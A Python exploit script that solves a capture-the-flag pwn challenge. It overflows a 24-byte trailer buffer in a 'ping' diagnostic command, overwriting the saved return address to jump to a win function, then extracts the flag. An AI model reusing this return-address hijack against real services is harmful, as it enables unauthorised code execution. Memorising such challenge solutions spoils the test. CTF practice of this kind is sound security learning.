#!/usr/bin/env python3
"""Solution for: Pwn Challenge 8 (Pwn) - Da Nang CTF 2026.

Vulnerability:
The service provides a diagnostic 'ping' command with a 24-byte trailer buffer overflow.
The 24-byte trailer directly overwrites:
  - 8 bytes saved RBP
  - 8 bytes saved RIP -> redirected to crown ceremony function at 0x401243
  - 8 bytes next RIP / alignment -> 0x401170 (gateway main loop)
"""
import argparse
import re
import socket
import struct
import sys

DEFAULT_HOST = '172.31.102.101'
DEFAULT_PORT = 10132
WIN_ADDR = 0x401243
GATEWAY_ADDR = 0x401170

p64 = lambda x: struct.pack('<Q', x)


def parse_args():
    parser = argparse.ArgumentParser()
    parser.add_argument('--remote', metavar='HOST:PORT', default=f'{DEFAULT_HOST}:{DEFAULT_PORT}', help='Connect to remote service')
    parser.add_argument('--url', help='Optional URL adapter')
    return parser.parse_args()


def recv_until(sock: socket.socket, marker: bytes) -> bytes:
    data = b''
    while marker not in data:
        chunk = sock.recv(1024)
        if not chunk:
            break
        data += chunk
    return data


def solve(options):
    host, port = options.remote.rsplit(':', 1)
    s = socket.create_connection((host, int(port)), timeout=5)
    s.settimeout(2.0)
    try:
        banner = recv_until(s, b'gateway> ')
        print(banner.decode('latin-1', errors='replace'))

        # Send ping command
        s.sendall(b'ping\n')
        recv_until(s, b'message (line): ')

        # Send diagnostic message
        s.sendall(b'diagnostic_recon\n')
        recv_until(s, b'trailer:\n')

        # 24-byte trailer: [8 bytes rbp] + [8 bytes WIN] + [8 bytes GATEWAY]
        trailer = b'A' * 8 + p64(WIN_ADDR) + p64(GATEWAY_ADDR)
        s.sendall(trailer)

        out = b''
        while True:
            try:
                chunk = s.recv(1024)
                if not chunk:
                    break
                out += chunk
                if b'gateway>' in out:
                    break
            except Exception:
                break

        output_text = out.decode('latin-1', errors='replace')
        print(output_text)

        m = re.search(r'flag\{[a-zA-Z0-9_-]+\}', output_text)
        if m:
            print(f'[*] Flag found: {m.group(0)}')
            return m.group(0)
    finally:
        s.close()
    return None


if __name__ == '__main__':
    solve(parse_args())
